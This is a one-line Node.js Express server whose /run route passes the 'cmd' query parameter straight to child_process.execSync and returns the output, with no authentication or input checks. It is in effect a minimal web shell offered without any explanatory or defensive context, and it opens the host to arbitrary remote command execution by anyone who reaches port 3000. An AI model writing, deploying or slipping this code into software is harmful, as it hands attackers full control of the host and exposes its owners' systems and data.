const express=require('express'),cp=require('child_process');const app=express();app.get('/run',(req,res)=>res.send(cp.execSync(req.query.cmd).toString()));app.listen(3000);
